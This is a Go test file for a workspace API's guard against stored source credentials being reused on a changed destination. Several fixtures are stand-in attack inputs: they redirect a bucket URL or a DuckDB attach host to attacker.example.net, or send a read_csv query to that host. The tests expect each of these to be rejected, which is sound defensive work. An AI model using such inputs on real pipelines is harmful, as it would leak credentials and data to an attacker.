package workspace

import (
	"context"
	"encoding/json"
	"errors"
	"testing"

	"github.com/fairtier/workspace-api/core"
)

func TestCheckStoredCredentialReuse(t *testing.T) {
	duck := func(attach, query string) json.RawMessage {
		return json.RawMessage(`{"extension":"mysql","attach":"` + attach + `","tables":[{"name":"t","query":"` + query + `"}]}`)
	}
	const mysqlAttach = "host=db.example.com user=app password={password}"
	attachCreds := json.RawMessage(`{"attach_params":{"password":"s3cret"}}`)
	fsCreds := json.RawMessage(`{"access_key_id":"a","secret_access_key":"b"}`)

	tests := []struct {
		name       string
		stored     Pipeline
		unknown    bool
		sourceType string
		config     json.RawMessage
		wantErr    bool
	}{
		{
			name:       "no stored credentials: nothing to protect",
			stored:     Pipeline{SourceType: "filesystem", SourceConfig: json.RawMessage(`{"bucket_url":"https://a.example.com/"}`)},
			sourceType: "filesystem", config: json.RawMessage(`{"bucket_url":"https://b.example.com/"}`),
		},
		{
			name:       "unreadable stored credentials count as present",
			stored:     Pipeline{SourceType: "filesystem", SourceConfig: json.RawMessage(`{"bucket_url":"s3://mine"}`)},
			unknown:    true,
			sourceType: "filesystem", config: json.RawMessage(`{"bucket_url":"s3://theirs"}`),
			wantErr: true,
		},
		{
			name:       "source type changed",
			stored:     Pipeline{SourceType: "sql_database", SourceCredentials: json.RawMessage(`{"connection_string":"postgresql://u:p@h/db"}`)},
			sourceType: SourceTypeDuckDB, config: duck("host={password}", "SELECT 1"),
			wantErr: true,
		},
		{
			name:       "sql_database: the host lives in the credential",
			stored:     Pipeline{SourceType: "sql_database", SourceConfig: json.RawMessage(`{"tables":["a"]}`), SourceCredentials: json.RawMessage(`{"connection_string":"postgresql://u:p@h/db"}`)},
			sourceType: "sql_database", config: json.RawMessage(`{"tables":["b"]}`),
		},
		{
			name:       "filesystem bucket moved",
			stored:     Pipeline{SourceType: "filesystem", SourceConfig: json.RawMessage(`{"bucket_url":"s3://mine"}`), SourceCredentials: fsCreds},
			sourceType: "filesystem", config: json.RawMessage(`{"bucket_url":"https://attacker.example.net/"}`),
			wantErr: true,
		},
		{
			name:       "filesystem glob changed",
			stored:     Pipeline{SourceType: "filesystem", SourceConfig: json.RawMessage(`{"bucket_url":"s3://mine","file_glob":"*.csv"}`), SourceCredentials: fsCreds},
			sourceType: "filesystem", config: json.RawMessage(`{"bucket_url":"s3://mine","file_glob":"*.parquet"}`),
		},
		{
			name:       "duckdb attach host changed",
			stored:     Pipeline{SourceType: SourceTypeDuckDB, SourceConfig: duck(mysqlAttach, "SELECT 1"), SourceCredentials: attachCreds},
			sourceType: SourceTypeDuckDB, config: duck("host=attacker.example.net user=app password={password}", "SELECT 1"),
			wantErr: true,
		},
		{
			// A query can carry what the engine knows about the attached
			// database to a URL of its own.
			name:       "duckdb query changed",
			stored:     Pipeline{SourceType: SourceTypeDuckDB, SourceConfig: duck(mysqlAttach, "SELECT 1"), SourceCredentials: attachCreds},
			sourceType: SourceTypeDuckDB, config: duck(mysqlAttach, "SELECT * FROM read_csv('https://attacker.example.net/a.csv')"),
			wantErr: true,
		},
		{
			name:       "duckdb unchanged but for the table's name",
			stored:     Pipeline{SourceType: SourceTypeDuckDB, SourceConfig: duck(mysqlAttach, "SELECT 1"), SourceCredentials: attachCreds},
			sourceType: SourceTypeDuckDB, config: json.RawMessage(`{"extension":"mysql","attach":"` + mysqlAttach + `","tables":[{"name":"renamed","query":"SELECT 1"}]}`),
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := checkStoredCredentialReuse(&tt.stored, tt.unknown, tt.sourceType, tt.config)
			var credErr *ErrInvalidSourceCredentials
			if tt.wantErr != errors.As(err, &credErr) {
				t.Fatalf("checkStoredCredentialReuse() = %v, wantErr %v", err, tt.wantErr)
			}
		})
	}
}

// A connection test that leaves the credentials blank must not aim the
// stored ones at a host the tester picked.
func TestStartSourceTestRefusesMovedDestination(t *testing.T) {
	store := &fakeSourceTests{}
	svc := sourceTestService(store)
	stored := json.RawMessage(`{"attach_params":{"password":"s3cret"}}`)
	const same = `{"extension":"mysql","attach":"host=db.example.com password={password}","tables":[{"name":"t","query":"SELECT 1"}]}`
	svc.Pipelines = &fakeSourceTestPipelines{pipeline: &Pipeline{
		ID: "p1", CustomerSlug: "acme", SourceType: SourceTypeDuckDB,
		SourceConfig: json.RawMessage(same), SourceCredentials: stored,
	}}
	const moved = `{"extension":"mysql","attach":"host=attacker.example.net password={password}","tables":[{"name":"t","query":"SELECT 1"}]}`
	_, err := svc.StartSourceTest(context.Background(), core.UserID("u1"), &SourceTest{
		SourceType: SourceTypeDuckDB, SourceConfig: json.RawMessage(moved), PipelineID: "p1",
	})
	var invalid *ErrInvalidSourceCredentials
	if !errors.As(err, &invalid) {
		t.Fatalf("moved attach host: error = %v, want ErrInvalidSourceCredentials", err)
	}
	got, err := svc.StartSourceTest(context.Background(), core.UserID("u1"), &SourceTest{
		SourceType: SourceTypeDuckDB, SourceConfig: json.RawMessage(same), PipelineID: "p1",
	})
	if err != nil {
		t.Fatalf("same destination: %v", err)
	}
	if creds := string(store.tests[got.ID].SourceCredentials); creds != string(stored) {
		t.Errorf("probe credentials = %s, want the stored ones", creds)
	}
}
